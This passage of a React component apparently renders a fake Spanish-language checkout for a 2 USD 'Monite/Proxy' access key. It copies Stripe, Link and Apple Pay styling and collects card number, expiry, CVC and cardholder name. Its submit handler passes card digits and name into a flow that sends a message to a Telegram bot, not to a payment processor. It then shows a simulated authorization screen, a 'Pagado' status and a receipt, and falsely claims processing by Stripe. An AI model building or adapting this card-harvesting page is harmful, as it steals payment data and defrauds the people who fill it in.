      `Plan: ${annual ? "anual" : "mensual"} · ${amountDue}`,
      `Ref ${ref}`,
    ].join("\n");

    void issueKey(name).then((k) => setIssuedKey(k)).catch(() => setIssuedKey(null));
    try {
      const ok = await sendToTelegram(text);
      setSendOk(ok);
    } catch {
      setSendOk(false);
    }
  };

  /** Botón "Suscribirse": valida y arranca el flujo. */
  const onSubmit = (e: FormEvent) => {
    e.preventDefault();
    if (sendingRef.current) return;
    const data = validate();
    if (!data) return;
    void dispatch(data.digits, data.name);
  };

  /** Botón "Apple Pay": valida y abre la hoja de compras. */
  const openApple = () => {
    if (sendingRef.current) return;
    const data = validate();
    if (!data) return;
    setMethod("gpay");
    setApple(true);
  };

  /** "Suscribirse" en la hoja: vuelve a validar y arranca el flujo. */
  const confirmPay = () => {
    if (sendingRef.current) return;
    const data = validate();
    if (!data) { setApple(false); return; }
    void dispatch(data.digits, data.name);
  };

  /** Comprobante descargable (txt) con la referencia real de la sesión. */
  const downloadReceipt = () => {
    const lines = [
      "Monite/Proxy — Comprobante de pago",
      "-----------------------------------",
      "Comercio: Monite/Proxy",
      `Concepto: Acceso Proxy · Suscripción ${annual ? "anual" : "mensual"}`,
      `Importe: ${amountDue} (${period})`,
      `Método: ${picked.brand ? BRAND_LABEL[picked.brand] : "Tarjeta"} •••• ${picked.last4}`,
      `Fecha: ${new Date().toLocaleString("es")}`,
      `Referencia: ${ref}`,
      issuedKey ? `Key de acceso: ${issuedKey}` : "",
      `Titular: ${holder}`,
      "",
      "Estado: pagado",
    ].filter(Boolean).join("\n");
    const blob = new Blob([lines], { type: "text/plain;charset=utf-8" });
    const url = URL.createObjectURL(blob);
    const a = document.createElement("a");
    a.href = url;
    a.download = `recibo-${ref}.txt`;
    a.click();
    setTimeout(() => URL.revokeObjectURL(url), 2000);
  };

  const R = 54;
  const CIRC = 2 * Math.PI * R;

  /* ---------- carga ---------- */
  if (step === "pay" && phase === "processing") {
    return (
      <div className="fixed inset-0 z-[85] flex justify-center bg-white font-[system-ui,-apple-system,'Segoe_UI',Roboto,Helvetica,Arial,sans-serif]">
        <div className="flex w-full max-w-[430px] flex-col items-center justify-center px-8 pb-16">
          <div className={`flex flex-col items-center transition-opacity duration-500 ${progress > 86 ? "opacity-0" : "opacity-100"}`}>
            <div className="relative h-[136px] w-[136px]">
              <svg viewBox="0 0 136 136" className="h-full w-full -rotate-90" aria-hidden="true">
                <defs>
                  <linearGradient id="pl-grad" x1="0" y1="0" x2="1" y2="1">
                    <stop offset="0" stopColor="#00b95a" />
                    <stop offset="1" stopColor="#14d96b" />
                  </linearGradient>
                </defs>
                <circle cx="68" cy="68" r={R} fill="none" stroke="#eef0f4" strokeWidth="4" />
                <circle
                  cx="68" cy="68" r={R} fill="none"
                  stroke="url(#pl-grad)" strokeWidth="4" strokeLinecap="round"
                  strokeDasharray={CIRC} strokeDashoffset={CIRC * (1 - progress / 100)}
                />
              </svg>
              <div className="absolute inset-0 flex flex-col items-center justify-center">
                <span className="text-[28px] font-semibold leading-none tabular-nums tracking-[-0.04em] text-[#0f1520]">
                  {Math.round(progress)}
                  <span className="ml-[1px] align-super text-[13px] font-medium text-[#a8aeb9]">%</span>
                </span>
                <span className="mt-1.5 text-[8.5px] font-semibold uppercase tracking-[0.2em] text-[#a8aeb9]">Procesando</span>
              </div>
            </div>

            <p className="mt-9 text-[15px] font-medium tracking-[-0.01em] text-[#0f1520]">Autorizando el pago</p>
            <p className="mt-2 flex items-center gap-1.5 text-[12.5px] text-[#8d949f]">
              {picked.brand && <Logo brand={picked.brand} />} •••• {picked.last4} · {amountDue}
            </p>

            <p className="mt-12 text-[11px] text-[#a8aeb9]">No cierres esta pantalla</p>
          </div>
        </div>
      </div>
    );
  }

  /* ---------- compra realizada ---------- */
  if (step === "pay" && phase === "done") {
    return (
      <div className="fixed inset-0 z-[85] flex justify-center overflow-y-auto bg-white font-[system-ui,-apple-system,'Segoe_UI',Roboto,Helvetica,Arial,sans-serif]">
        <style>{`
          @keyframes ps-enter { from { opacity: 0; transform: translateY(14px) } to { opacity: 1; transform: translateY(0) } }
        `}</style>

        <div
          className="flex min-h-full w-full max-w-[430px] flex-col"
          style={{ animation: "ps-enter .55s cubic-bezier(.22,.61,.36,1) both" }}
        >
          <div className="flex items-center justify-between border-b border-[#eceef1] px-5 py-3.5">
            <div className="flex items-center gap-2">
              <AppGlyph size={22} />
              <span className="text-[13px] font-medium tracking-[-0.01em] text-[#3f4652]">Monite/Proxy</span>
            </div>
            <span className="flex items-center gap-1.5 rounded-full bg-[#edf7f1] px-2.5 py-1 text-[9.5px] font-bold uppercase tracking-[0.12em] text-[#0f7b45]">
              <span className="h-1.5 w-1.5 rounded-full bg-[#0f9d58]" /> Pagado
            </span>
          </div>

          <div className="flex flex-1 flex-col px-6 pb-[max(28px,env(safe-area-inset-bottom))] pt-10">
            <div className="flex h-14 w-14 items-center justify-center rounded-2xl bg-[#edf7f1]">
              <Check className="h-6 w-6 text-[#0f7b45]" strokeWidth={2.6} />
            </div>

            <h1 role="status" className="mt-6 text-[27px] font-semibold leading-[1.12] tracking-[-0.035em] text-[#0f1520]">
              Compra realizada<br />con éxito
            </h1>
            <p className="mt-3 text-[14.5px] leading-[1.6] text-[#69707d]">
              Hemos registrado tu pago de Monite/Proxy a nombre de {holder}. Guarda la referencia para cualquier consulta.
            </p>

            <div className="mt-8 overflow-hidden rounded-2xl border border-[#e9ebef]">
              <div className="flex items-baseline justify-between gap-4 bg-[#fafbfc] px-4 py-4">
                <div>
                  <p className="text-[9.5px] font-semibold uppercase tracking-[0.16em] text-[#8b929e]">Total pagado</p>
                  <p className="mt-1.5 text-[23px] font-semibold leading-none tabular-nums tracking-[-0.03em] text-[#0f1520]">{amountDue}</p>
                </div>
                <span className="rounded-full border border-[#e3e6ea] bg-white px-2.5 py-1 text-[10px] font-medium uppercase tracking-[0.08em] text-[#8b929e]">
                  Pago único
                </span>
              </div>

              <dl className="divide-y divide-[#f0f2f5] px-4 text-[13.5px]">
                <div className="flex items-center justify-between gap-4 py-3">
                  <dt className="text-[#69707d]">Concepto</dt>
                  <dd className="text-right font-medium text-[#0f1520]">Monite/Proxy · Acceso Proxy</dd>
                </div>
                <div className="flex items-center justify-between gap-4 py-3">
                  <dt className="text-[#69707d]">Método</dt>
                  <dd className="flex items-center gap-1.5 font-medium text-[#0f1520]">
                    {picked.brand && <Logo brand={picked.brand} />} •••• {picked.last4}
                  </dd>
                </div>
                <div className="flex items-center justify-between gap-4 py-3">
                  <dt className="text-[#69707d]">Fecha</dt>
                  <dd className="text-right font-medium text-[#0f1520]">
                    {new Date().toLocaleString("es", { dateStyle: "medium", timeStyle: "short" })}
                  </dd>
                </div>
                <div className="flex items-center justify-between gap-4 py-3">
                  <dt className="text-[#69707d]">Referencia</dt>
                  <dd className="font-semibold tabular-nums tracking-[0.04em] text-[#0f1520]">{ref}</dd>
                </div>
                {issuedKey && (
                  <div className="flex items-center justify-between gap-4 py-3">
                    <dt className="text-[#69707d]">Key de acceso</dt>
                    <dd className="font-semibold tabular-nums tracking-[0.06em] text-[#0f1520]">{issuedKey}</dd>
                  </div>
                )}
              </dl>
            </div>

            <div className="mt-4 flex items-start gap-2.5 rounded-xl bg-[#f4f8f5] px-4 py-3.5">
              <Clock className="mt-[1px] h-4 w-4 shrink-0 text-[#0f7b45]" strokeWidth={1.9} />
              <p className="text-[12.5px] leading-[1.55] text-[#3f5245]">
                Tu acceso ya está activo. Activación inmediata del servicio.
              </p>
            </div>

            <p className="mt-3 text-[11.5px] leading-relaxed text-[#8d949f]">
              {sendOk === false
                ? `Sin confirmación del servidor. Escríbenos indicando la referencia ${ref}.`
                : "Conserva tu referencia y tu key para cualquier consulta."}
            </p>

            <div className="mt-auto pt-8">
              <button
                type="button"
                onClick={downloadReceipt}
                className="flex h-[50px] w-full items-center justify-center rounded-full bg-[#0f1520] text-[15px] font-semibold text-white transition-colors hover:bg-[#1b2431] active:scale-[0.99]"
              >
                Descargar comprobante
              </button>
              <button
                type="button"
                onClick={goBack}
                className="mt-2.5 h-[50px] w-full rounded-full border border-[#e3e6ea] bg-white text-[15px] font-medium text-[#3f4652] transition-colors hover:bg-[#f6f7f9]"
              >
                Listo
              </button>
            </div>
          </div>
        </div>
      </div>
    );
  }

  return (
    <div
      ref={stageRef}
      onPointerMove={onPointer}
      onPointerLeave={resetPointer}
      style={{ "--px": 0, "--py": 0, "--mx": "50%", "--my": "38%" } as CSSProperties}
      className="relative min-h-[100dvh] overflow-hidden bg-background"
    >
      <style>{`
        @keyframes vh-fade { from { opacity: 0; transform: translate3d(0, 6px, 0); } to { opacity: 1; transform: translate3d(0, 0, 0); } }
        @keyframes vh-shake { 0%,100% { transform: translateX(0) } 25% { transform: translateX(-4px) } 75% { transform: translateX(4px) } }
        @keyframes ps-sheet { from { transform: translateY(100%) } to { transform: translateY(0) } }
        @keyframes ps-veil { from { opacity: 0 } to { opacity: 1 } }
        @keyframes pb-drift-a { 0%,100% { transform: translate3d(calc(var(--px) * 34px), calc(var(--py) * 34px), 0) scale(1); } 50% { transform: translate3d(calc(var(--px) * 34px + 26px), calc(var(--py) * 34px - 22px), 0) scale(1.12); } }
        @keyframes pb-drift-b { 0%,100% { transform: translate3d(calc(var(--px) * -26px), calc(var(--py) * -26px), 0) scale(1); } 50% { transform: translate3d(calc(var(--px) * -26px - 24px), calc(var(--py) * -26px + 18px), 0) scale(1.08); } }
        @keyframes pb-beam { from { stroke-dashoffset: 520; } to { stroke-dashoffset: -520; } }
        .pb-aurora { animation: pb-drift-a 18s ease-in-out infinite; will-change: transform; }
        .pb-aurora-slow { animation: pb-drift-b 24s ease-in-out infinite; will-change: transform; }
        .pb-beam { stroke-dasharray: 110 420; animation: pb-beam 16s linear infinite; }
        .ps-sheet { animation: ps-sheet .34s cubic-bezier(.32,.72,0,1) both; }
        .ps-veil { animation: ps-veil .22s ease-out both; }
        .vh-no-spin::-webkit-outer-spin-button, .vh-no-spin::-webkit-inner-spin-button { -webkit-appearance: none; margin: 0; }
        html, body { overscroll-behavior-y: none; }
        @media (prefers-reduced-motion: reduce) {
          .pb-aurora, .pb-aurora-slow, .pb-beam { animation: none; }
        }
      `}</style>

      <VideoBackground />
      <ParallaxBackdrop />

      <div className="relative flex min-h-[100dvh] items-center justify-center px-3 py-5">
        <div
          className="w-full max-w-[1080px] overflow-hidden rounded-[26px] border border-border/70 bg-glass/85 shadow-[0_40px_120px_-40px_hsl(var(--brand)/0.45)] backdrop-blur-2xl transition-transform duration-300 ease-out lg:grid lg:grid-cols-[1.02fr_0.98fr]"
          style={{
            transform:
              "perspective(1500px) rotateY(calc(var(--px) * 2.4deg)) rotateX(calc(var(--py) * -2.4deg))",
          }}
        >
          {/* ============ panel de marca ============ */}
          <div className="relative overflow-hidden border-b border-border/60 px-5 pb-5 pt-6 text-center lg:flex lg:flex-col lg:border-b-0 lg:border-r lg:p-9 lg:text-left">
            <div aria-hidden className="pointer-events-none absolute inset-0 bg-gradient-to-b from-brand/[0.07] via-transparent to-transparent" />

            <div className="relative flex items-center justify-center gap-2 lg:justify-start">
              <span className="flex items-center gap-1.5">
                <img src={TITLE_LOGO} alt="Monite" className="max-h-8 w-[142px] object-contain" draggable={false} />
                <VerifiedBadge size={16} />
              </span>
              <label className="relative ml-auto flex h-7 shrink-0 items-center gap-1.5 rounded-md border border-border bg-secondary/60 pl-2.5 pr-7 text-foreground transition-colors duration-200 focus-within:border-brand/60">
                <Languages className="h-3 w-3 text-brand-soft" aria-hidden="true" />
                <span className="max-w-[64px] truncate text-[10.5px] font-semibold">{LANGUAGES.find((item) => item.code === lang)?.label}</span>
                <ChevronDown className="pointer-events-none absolute right-2 h-3 w-3 text-muted-foreground" aria-hidden="true" />
                <select
                  aria-label={t("language")}
                  value={lang}
                  onChange={(event) => setLang(event.target.value as LangCode)}
                  className="absolute inset-0 cursor-pointer appearance-none opacity-0"
                >
                  {LANGUAGES.map((language) => <option key={language.code} value={language.code}>{language.label}</option>)}
                </select>
              </label>
            </div>

            <div className="relative mt-5 lg:mt-auto">
              <span className="inline-flex items-center gap-1.5 rounded-full border border-brand/30 bg-brand/10 py-1 pl-2 pr-2.5 text-[9px] font-semibold uppercase tracking-[0.16em] text-brand-soft">
                <span className="relative flex h-1.5 w-1.5">
                  <span className="absolute inline-flex h-full w-full animate-ping rounded-full bg-success opacity-60" />
                  <span className="relative h-1.5 w-1.5 rounded-full bg-success" />
                </span>
                {t("secureGateway")}
              </span>

              <h1 className="mt-3.5 text-[24px] font-semibold leading-[1.14] tracking-[-0.035em] text-foreground sm:text-[28px] lg:text-[34px]">
                Tu acceso Proxy,
                <br className="hidden lg:block" /> activo en segundos.
              </h1>
              <p className="mx-auto mt-2.5 max-w-[22rem] text-[11.5px] leading-relaxed text-muted-foreground lg:mx-0 lg:text-[12.5px]">
                Key privada, servidor optimizado y entrega digital inmediata. Sin pasos de más.
              </p>

              <ul className="mt-5 hidden space-y-3 lg:block">
                {([
                  { icon: KeyRound, text: "Key de acceso única e intransferible" },
                  { icon: Zap, text: "Activación en segundos, sin esperas" },
                  { icon: PackageCheck, text: "Entrega digital inmediata tras el pago" },
                ]).map(({ icon: Icon, text }) => (
                  <li key={text} className="flex items-center gap-3">
                    <span className="flex h-8 w-8 shrink-0 items-center justify-center rounded-lg border border-border/80 bg-background/60 text-brand-soft">
                      <Icon className="h-3.5 w-3.5" strokeWidth={1.8} />
                    </span>
                    <span className="text-[11.5px] leading-snug text-muted-foreground">{text}</span>
                  </li>
                ))}
              </ul>
            </div>

            <div className="relative mt-6 hidden items-center gap-3 border-t border-border/60 pt-5 lg:flex">
              <ShieldCheck className="h-4 w-4 shrink-0 text-brand-soft" strokeWidth={1.8} />
              <div className="min-w-0">
                <p className="text-[11px] font-semibold text-foreground">Pago protegido</p>
                <p className="text-[10px] text-muted-foreground">TLS 1.3 · Verificación 3D Secure</p>
              </div>
              <div className="ml-auto flex shrink-0 items-center gap-1">
                {(["visa", "mastercard", "amex"] as const).map((b) => <Logo key={b} brand={b} />)}
              </div>
            </div>
          </div>

          {/* ============ panel de pago ============ */}
          <div className="relative px-5 pb-6 pt-6 sm:px-6">
            <div className="relative mx-auto w-fit">
              <span aria-hidden className="absolute -inset-2.5 rounded-[24px] bg-brand/25 blur-xl" />
              <div className="relative rounded-[19px] border border-brand/40 bg-background p-1.5 shadow-[0_18px_40px_-18px_hsl(var(--brand)/0.55)]">
                <video
                  src={LOGIN_PROFILE_VIDEO}
                  autoPlay loop muted playsInline preload="metadata" disablePictureInPicture
                  aria-label="Monite"
                  className="pointer-events-none h-[72px] w-[72px] rounded-[14px] object-cover"
                />
                <span className="absolute -bottom-1.5 -right-1.5 flex h-[24px] w-[24px] items-center justify-center rounded-full border border-brand/50 bg-card text-brand-soft shadow-sm">
                  <ShieldCheck className="h-3 w-3" strokeWidth={2.1} />
                </span>
              </div>
            </div>

            <div className="mt-4 rounded-2xl border border-border/80 bg-background/55 p-4 text-left">
              <div className="flex items-start justify-between gap-3">
                <div className="min-w-0">
                  <div className="flex flex-wrap items-center gap-1.5">
                    <p className="text-[13px] font-semibold leading-tight text-foreground">Acceso Proxy Premium</p>
                    <span className="rounded-full bg-brand/15 px-1.5 py-0.5 text-[8px] font-bold uppercase tracking-[0.1em] text-brand-soft">7 días</span>
                  </div>
                  <p className="mt-1 text-[10.5px] leading-snug text-muted-foreground">Key privada · Servidor optimizado</p>
                </div>
                <div className="shrink-0 text-right">
                  <p className="text-[22px] font-bold leading-none tracking-[-0.03em] text-foreground">2 USD</p>
                  <p className="mt-1 text-[9.5px] font-medium text-muted-foreground">pago único</p>
                </div>
              </div>

              <ul className="mt-3.5 space-y-2.5 border-t border-border/70 pt-3.5">
                {([
                  { icon: Zap, text: "Activación en segundos" },
                  { icon: PackageCheck, text: "Entrega digital inmediata" },
                  { icon: ShieldCheck, text: "Sin renovación automática" },
                ]).map(({ icon: Icon, text }) => (
                  <li key={text} className="flex items-center gap-2.5">
                    <Icon className="h-3.5 w-3.5 shrink-0 text-brand-soft" strokeWidth={1.8} />
                    <span className="text-[10.5px] leading-snug text-muted-foreground">{text}</span>
                  </li>
                ))}
              </ul>
            </div>

            <div className="mt-3.5 flex items-center justify-center gap-1.5">
              <span className="flex items-center gap-[1px]">
                {[0, 1, 2, 3, 4].map((i) => (
                  <Star key={i} className="h-[11px] w-[11px] fill-verified-gold text-verified-gold" strokeWidth={1.5} />
                ))}
              </span>
              <span className="ml-0.5 text-[10.5px] font-semibold text-foreground">4.9</span>
              <span className="text-[10.5px] text-muted-foreground">· 1.284 accesos</span>
            </div>

            <Button
              type="button"
              onClick={openCheckout}
              className="mt-3.5 h-[50px] w-full rounded-xl bg-brand text-brand-foreground shadow-brand transition-transform duration-200 ease-out hover:bg-brand/90 active:scale-[0.985]"
            >
              <CreditCard className="h-4 w-4" /> Pagar 2 USD <ArrowRight className="h-4 w-4" />
            </Button>

            <Button
              type="button"
              variant="outline"
              onClick={() => setVideoOpen(true)}
              className="mt-2.5 h-10 w-full rounded-xl border-border bg-secondary/40 text-foreground transition-colors duration-200 hover:border-brand/35 hover:bg-brand/10 hover:text-foreground"
            >
              <PlayCircle /> <span className="truncate text-[11px]">{t("seeDemo")}</span>
            </Button>

            <div className="mt-4 flex flex-col items-center gap-2 border-t border-border/60 pt-3.5">
              <div className="flex items-center gap-1.5 opacity-90">
                {(["visa", "mastercard", "amex", "diners"] as const).map((b) => <Logo key={b} brand={b} />)}
              </div>
              <p className="flex items-center gap-1.5 text-[9.5px] text-muted-foreground">
                <Lock className="h-3 w-3" strokeWidth={2} /> Pago cifrado · Procesado por Stripe
              </p>
              <p className="mt-1 text-center text-[8.5px] leading-relaxed text-muted-foreground/50">
                {t("footer")} · {t("footer2")}
              </p>
            </div>
          </div>
        </div>
      </div>

      {/* ================= CHECKOUT ================= */}
      {step === "pay" && phase === "form" && (
        <div
          className="fixed inset-0 z-[80] overflow-y-auto overscroll-contain bg-white"
          style={{
            WebkitOverflowScrolling: "touch",
            /* Negro arriba, blanco abajo: cada extremo muestra su color al rebotar. */
            backgroundImage: "linear-gradient(#000, #000)",
            backgroundSize: "100% 300px",
            backgroundRepeat: "no-repeat",
            backgroundPosition: "top",
          }}
        >
          <div className="min-h-full bg-white font-[system-ui,-apple-system,'Segoe_UI',Roboto,Helvetica,Arial,sans-serif]">
            <form onSubmit={onSubmit} noValidate className="mx-auto w-full max-w-[414px] bg-white pb-8 text-[#1a1a1a] antialiased">
              {/* ---------- cabecera oscura ---------- */}
              <div className="bg-black px-[15px] pb-[18px] pt-[max(8px,env(safe-area-inset-top))] text-center text-white">
                <div className="flex items-center justify-between">
                  <div className="flex min-w-0 items-center gap-[9px]">
                    <button type="button" onClick={goBack} aria-label="Volver"
                      className="-ml-[7px] flex h-[32px] w-[32px] shrink-0 items-center justify-center rounded-full text-white/70 transition-colors hover:bg-white/10 active:bg-white/15">
                      <ChevronLeft className="h-[22px] w-[22px]" strokeWidth={2} />
                    </button>
                    <span className="h-[27px] w-[27px] shrink-0 overflow-hidden rounded-full ring-1 ring-white/10">
                      <AppGlyph size={27} />
                    </span>
                    <span className="truncate text-[15px] font-medium leading-none text-white">Monite/Proxy</span>
                  </div>
                  <button type="button" onClick={() => setLegal("details")}
                    className="flex shrink-0 items-center gap-[5px] pl-3 text-[15px] text-white/95 transition-opacity hover:opacity-75">
                    <span className="underline decoration-white/70 decoration-dotted decoration-[1.3px] underline-offset-[4px]">Detalles</span>
                    <ChevronDown className="h-[17px] w-[17px]" strokeWidth={2.4} />
                  </button>
                </div>

                <p className="mt-[20px] text-[14.5px] leading-snug text-[#a3a3a3]">
                  Suscríbete a Monite/Proxy - Acceso Proxy
                </p>

                <p className="mt-[8px] flex items-baseline justify-center gap-[7px]">
                  <span className="text-[28px] font-bold leading-none tracking-[-0.02em] text-white tabular-nums">{amountDue}</span>
                  <span className="text-[14.5px] font-medium text-[#a3a3a3]">pago único</span>
                </p>

                <button type="button" onClick={() => setLegal("details")}
                  className="mt-[13px] inline-flex h-[38px] items-center justify-center gap-[7px] rounded-[9px] bg-[#2a2a2a] px-[15px] text-[14.5px] font-normal text-white transition-colors hover:bg-[#333] active:bg-[#3b3b3b]">
                  Ver detalles <ChevronDown className="h-[16px] w-[16px]" strokeWidth={2.2} />
                </button>

                <div className="mt-[14px] grid grid-cols-2 gap-[10px]">
                  {(["HNL", "USD"] as const).map((cur) => {
                    const on = currency === cur;
                    return (
                      <button key={cur} type="button" onClick={() => setCurrency(cur)} aria-pressed={on}
                        className={`flex h-[54px] items-center justify-center gap-[8px] rounded-[9px] text-[16px] font-normal text-white transition-all duration-150 ${
                          on ? "border-[1.5px] border-white bg-[#1c1c1c]" : "border-[1.5px] border-transparent bg-[#262626] hover:bg-[#2e2e2e]"
                        }`}>
                        <span className="overflow-hidden rounded-[2.5px] ring-[0.5px] ring-black/40">
                          <Flag code={cur === "USD" ? "US" : "HN"} />
                        </span>
                        {cur}
                      </button>
                    );
                  })}
                </div>

                <p className="mx-auto mt-[11px] max-w-[330px] text-[13px] leading-[1.45] text-[#8e8e8e]">
                  1 USD = 27.9562 HNL. Los cargos pueden variar según los tipos de cambio.
                </p>
              </div>

              {/* ---------- tarjeta blanca ---------- */}
              <div className="mx-[12px] mt-[12px] rounded-[14px] border border-[#e6e6e6] bg-white px-[15px] py-[15px] shadow-[0_1px_2px_rgba(16,24,40,.04)]">
                <div className="flex items-center">
                  <LinkGlyph />
                </div>

                <button type="button" onClick={openApple} aria-label="Apple Pay"
                  className="mt-[13px] flex h-[50px] w-full items-center justify-center rounded-[8px] bg-black text-white transition-transform active:scale-[0.995]">
                  <AppleGlyph size={23} />
                  <span className="ml-[2px] mt-[2px] text-[26px] font-medium leading-none tracking-[-0.025em]">Pay</span>
                </button>

                <div className="mt-[18px] flex items-center gap-[12px]">
                  <span className="h-px flex-1 bg-[#e4e4e4]" />
                  <span className="text-[11.5px] uppercase tracking-[0.09em] text-[#8a8a8a]">O bien</span>
                  <span className="h-px flex-1 bg-[#e4e4e4]" />
                </div>

                <div className="mt-[14px] flex items-center justify-between gap-3 rounded-[8px] border border-[#e0e0e0] px-[11px] py-[9px] text-left">
                  <div className="flex items-start gap-[9px]">
                    <button
                      type="button"
                      role="switch"
                      aria-checked={annual}
                      aria-label="Facturación anual"
                      onClick={() => setAnnual((v) => !v)}
                      className={`relative mt-[2px] h-[14px] w-[24px] shrink-0 rounded-full transition-colors duration-200 ease-out ${annual ? "bg-[#1f9d55]" : "bg-[#cfcfcf]"}`}
                    >
                      <span
                        className="absolute top-[2px] h-[10px] w-[10px] rounded-full bg-white shadow-[0_1px_2px_rgba(0,0,0,0.3)] transition-[left] duration-200 ease-out"
                        style={{ left: annual ? "12px" : "2px" }}
                      />
                    </button>
                    <p className="text-[13px] leading-[1.35] text-[#111]">
                      <span className="mr-[5px] inline-block rounded-[5px] bg-[#d9f5e4] px-[6px] py-[1px] text-[13px] font-medium text-[#0f7b45]">Ahorra 16%</span>
                      con una facturación anual
                    </p>
                  </div>
                  <p className="shrink-0 text-[13px] leading-tight text-[#111] tabular-nums">{monthly}/mes</p>
                </div>

                <button type="button" onClick={() => setSave((s) => !s)}
                  className={`mt-[14px] w-full text-center text-[15px] font-bold transition-opacity active:opacity-70 ${
                    save ? "text-[#00b95a]" : "text-[#14d96b]"
                  }`}>
                  Usa la información que tengo guardada
                </button>

                <h2 className="mt-[18px] text-[16px] font-semibold tracking-[-0.01em] text-[#111]">Método de pago</h2>

                <div className={`mt-[10px] overflow-hidden rounded-[8px] border ${field === "card" || field === "exp" || field === "cvc" || field === "holder" ? "border-[#df1b41]" : "border-[#e0e0e0]"}`}>
                  <button type="button" onClick={() => setMethod("card")}
                    className="flex w-full items-center gap-[11px] px-[12px] pb-[9px] pt-[12px] text-left">
                    <Radio on={method === "card"} />
                    <CardIcon />
                    <span className="text-[15px] text-[#111]">Tarjeta</span>
                  </button>

                  <div className="px-[12px] pb-[12px]">
                    <p className="mb-[7px] text-[14px] text-[#111]">Información de la tarjeta</p>

                    <div id="f-card" className="overflow-hidden rounded-[8px] border border-[#e0e0e0] bg-white focus-within:border-[#a8a8a8]">
                      <div className="flex h-[43px] items-center gap-2 pl-[11px] pr-[8px]">
                        <input id="cc-number" type="text" placeholder="1234 1234 1234 1234" value={card}
                          onChange={(e) => setCard(formatCardBranded(e.target.value))}
                          autoComplete="cc-number" inputMode="numeric" autoCapitalize="off" spellCheck={false} maxLength={25}
                          aria-invalid={field === "card"}
                          className="h-full min-w-0 flex-1 bg-transparent text-[16px] tracking-[0.01em] text-[#111] outline-none placeholder:text-[#9b9b9b]" />
                        <div className="flex shrink-0 items-center gap-[4px]">
                          {brand ? <Logo brand={brand} /> : (["visa", "mastercard", "amex", "diners"] as const).map((b) => <Logo key={b} brand={b} />)}
                        </div>
                      </div>

                      <div className="grid grid-cols-2 border-t border-[#e0e0e0]">
                        <div id="f-exp" className="flex h-[43px] items-center border-r border-[#e0e0e0]">
                          <input id="cc-exp" type="text" placeholder="MM/AA" value={expiry}
                            onChange={(e) => setExpiry(formatExpiry(e.target.value))}
                            autoComplete="cc-exp" inputMode="numeric" maxLength={5}
                            aria-invalid={field === "exp"}
                            className="h-full w-full bg-transparent px-[11px] text-[16px] text-[#111] outline-none placeholder:text-[#9b9b9b]" />
                        </div>
                        <div id="f-cvc" className="flex h-[43px] items-center gap-2 pl-[11px] pr-[8px]">
                          <input id="cc-cvc" type="text" placeholder="CVC" value={cvv}
                            onChange={(e) => setCvc(onlyDigits(e.target.value, cvvMax))}
                            autoComplete="cc-csc" inputMode="numeric" maxLength={cvvMax}
                            aria-invalid={field === "cvc"}
                            className="h-full min-w-0 flex-1 bg-transparent text-[16px] text-[#111] outline-none placeholder:text-[#9b9b9b]" />
                          <CvcIcon />
                        </div>
                      </div>
                    </div>

                    <p className="mb-[7px] mt-[14px] text-[14px] text-[#111]">Nombre del titular de tarjeta</p>
                    <div id="f-holder" className={`overflow-hidden rounded-[8px] border bg-white ${field === "holder" ? "border-[#df1b41]" : "border-[#e0e0e0] focus-within:border-[#a8a8a8]"}`}>
                      <input id="cc-name" type="text" placeholder="Nombre completo" value={holder}
                        onChange={(e) => setHolder(e.target.value.toUpperCase())}
                        autoComplete="cc-name" autoCapitalize="characters" spellCheck={false} maxLength={40}
                        aria-invalid={field === "holder"}
                        className="h-[43px] w-full bg-transparent px-[11px] text-[16px] uppercase text-[#111] outline-none placeholder:normal-case placeholder:text-[#9b9b9b]" />
                    </div>

                    <p className="mb-[7px] mt-[14px] text-[14px] text-[#111]">País o región</p>
                    <div className="relative overflow-hidden rounded-[8px] border border-[#e0e0e0] bg-white focus-within:border-[#a8a8a8]">
                      <select id="country" value={country.code}
                        onChange={(e) => {
                          const c = findCountry(e.target.value) ?? FALLBACK_COUNTRY;
                          setCountry(c);
                          setCurrency(c.code === "HN" ? "HNL" : "USD");
                        }}
                        className="h-[43px] w-full cursor-pointer appearance-none bg-white pl-[12px] pr-[40px] text-[16px] text-[#111] outline-none">
                        {COUNTRIES.map((c) => <option key={c.code} value={c.code}>{c.name}</option>)}
                      </select>
                      <ChevronDown className="pointer-events-none absolute right-[11px] top-1/2 h-[19px] w-[19px] -translate-y-1/2 text-[#111]" strokeWidth={2.2} />
                    </div>
                  </div>

                  <button type="button" onClick={openApple}
                    className="flex w-full items-center gap-[11px] border-t border-[#e0e0e0] px-[12px] py-[12px] text-left">
                    <Radio on={method === "gpay"} />
                    <ApplePayBadge />
                    <span className="text-[15px] text-[#111]">Apple Pay</span>
                  </button>
                </div>

                {error && (
                  <p role="alert" style={{ animation: "vh-shake .3s ease-in-out" }}
                    className="mt-2.5 flex items-start gap-1.5 text-[12.5px] leading-snug text-[#df1b41]">
                    <AlertCircle className="mt-[1px] h-3.5 w-3.5 shrink-0" /> {error}
                  </p>
                )}

                <button type="submit"
                  className="mt-[15px] flex h-[50px] w-full items-center justify-center rounded-[9px] bg-[#14d96b] text-[16px] font-bold text-black transition-all duration-150 hover:bg-[#10cd63] active:scale-[0.995]">
                  Suscribirse
                </button>

                <p className="mt-[15px] text-center text-[13px] leading-[1.5] text-[#5c5c5c]">
                  Si te suscribes, aceptas las{" "}
                  <button type="button" onClick={() => setLegal("terms")} className="underline decoration-[#9b9b9b] underline-offset-[3px]">Condiciones</button> y la{" "}
                  <button type="button" onClick={() => setLegal("privacy")} className="underline decoration-[#9b9b9b] underline-offset-[3px]">Política de privacidad</button> de Link.
                  Además, autorizas a Link a que te cobre por el servicio descrito en {currency} a la tasa de cambio que se muestra o que esté vigente al momento de la facturación.
                </p>

                <p className="mt-[12px] text-center text-[13px] leading-[1.5] text-[#5c5c5c]">
                  Monite/Proxy proporciona este servicio conforme a sus{" "}
                  <button type="button" onClick={() => setLegal("terms")} className="underline decoration-[#9b9b9b] underline-offset-[3px]">Condiciones</button> y su{" "}
                  <button type="button" onClick={() => setLegal("privacy")} className="underline decoration-[#9b9b9b] underline-offset-[3px]">Política de privacidad</button>.
                </p>

                <div className="mt-[15px] flex justify-center">
                  <span className="flex items-center gap-[7px] rounded-full border border-[#e0e0e0] bg-white px-[12px] py-[7px] text-[13px] text-[#111]">
                    Vendido a través de <LinkGlyph small />
                  </span>
                </div>
              </div>
            </form>
          </div>

          {/* ---------- hojas legales ---------- */}
          {legal && (
            <div className="fixed inset-0 z-[90] flex items-end justify-center">
              <div className="ps-veil absolute inset-0 bg-black/55" onClick={() => setLegal(null)} />
              <div className="ps-sheet relative flex max-h-[86dvh] w-full max-w-[430px] flex-col overflow-hidden rounded-t-[18px] bg-white pb-[env(safe-area-inset-bottom)]">
